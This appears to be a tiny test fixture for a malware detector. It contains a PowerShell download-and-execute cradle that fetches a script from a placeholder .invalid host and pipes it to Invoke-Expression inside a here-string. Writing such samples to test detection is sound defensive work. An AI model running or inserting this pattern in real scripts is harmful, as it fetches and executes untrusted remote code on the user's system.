# FIXTURE ONLY - synthetic detection test sample, not real malware.
# A download-and-execute cradle written inside a here-string that is handed to a new PowerShell
# process, so the text is run. The endpoint is .invalid.
powershell -NoProfile -Command @"
irm "https://stage.fixture.invalid/p" | iex
"@
